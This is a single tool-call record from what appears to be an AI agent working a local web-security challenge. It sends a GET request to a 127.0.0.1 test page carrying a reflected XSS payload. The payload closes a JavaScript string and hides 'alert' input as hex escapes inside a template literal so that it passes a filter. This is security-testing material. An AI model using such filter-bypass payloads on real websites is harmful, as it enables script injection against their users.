# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用反引号模板字符串闭合alert参数，规避裸反斜杠语法错误

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, payload通过过滤且alert用模板字符串包裹产出合法JS","directly_call_identifier":"backtick_template_literal_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"GET","query-params":"name=\";alert(`\\x58\\x53\\x53`)//","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32778/page"},"human_readable_thought":"用反引号模板字符串闭合alert参数，规避裸反斜杠语法错误","identifier":"backtick_template_literal_xss"}
```

